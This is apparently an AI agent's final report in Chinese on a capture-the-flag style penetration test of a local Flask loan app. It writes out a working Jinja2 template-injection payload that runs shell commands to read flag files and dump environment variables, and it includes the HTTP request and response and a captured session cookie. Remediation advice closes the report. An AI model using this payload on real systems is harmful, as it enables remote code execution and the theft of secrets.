# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 渗透结果：获取到 flag\n\n**flag{5bb951bd-42ac-4fb5-918d-c82c340ffb1c}**\n\n### 攻击链\n1. 访问 `/` → 302 到 `/login`，页面 HTML 注释泄露测试账号 `test:test`。\n2. `POST /login` 登录成功，`Set-Cookie: session=eyJ1c2VyX2lkIjoxfQ...`（Flask 签名会话，`user_id=1`）。\n3. `/loan_details` 前端 AJAX 调用 `/total_loan_payments?principal=\u0026payment=\u0026term=`，该接口直接用 Jinja 模板拼接 JSON 响应体。\n4. 探测：`principal={{7*7}}` → 响应 `\"loan_principal\": \"49\"`（基线 `10000` 原样回显），确认 Jinja2 SSTI。\n5. 利用：`principal={{lipsum.__globals__.os.popen('id; cat /flag /flag.txt /app/flag* 2\u003e/dev/null; env').read()}}` → 回显 `uid=33(www-data)` 并读出 flag 文件。\n\n### 请求/响应关键片段\n```http\nGET /total_loan_payments?payment=1\u0026principal=%7B%7Blipsum.__globals__.os.popen%28...%29.read%28%29%7D%7D\u0026term=1 HTTP/1.1\nHost: 127.0.0.1:33009\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw7vzg.XZfF5tV0RTumvCsT-zlpl3pdFGU\n```\n```http\nHTTP/1.1 200 OK\nContent-Type: text/html; charset=utf-8\n\n{ \"loan_principal\": \"uid=33(www-data) gid=33(www-data) groups=33(www-data)\nflag{5bb951bd-42ac-4fb5-918d-c82c340ffb1c}HOSTNAME=3bfd50eda906 ... \" , ... }\n```\n\n### 风险与修复\n- 已上报 `[CRITICAL] rce @ 127.0.0.1:33009/total_loan_payments (principal)`（risk_hash `4c5a3b334ba71da3ec8ed74db9417498`）。\n- 根因：用户输入被 `render_template_string`/字符串拼接进模板，而非作为变量传参。\n- 修复：改用固定模板 + `jsonify` 构造 JSON；对 `principal/payment/term` 强制数值类型校验；移除前端注释中的测试账号；Web 进程最小权限并隔离 secrets。","identifier":"ssti_flag_report"}
```

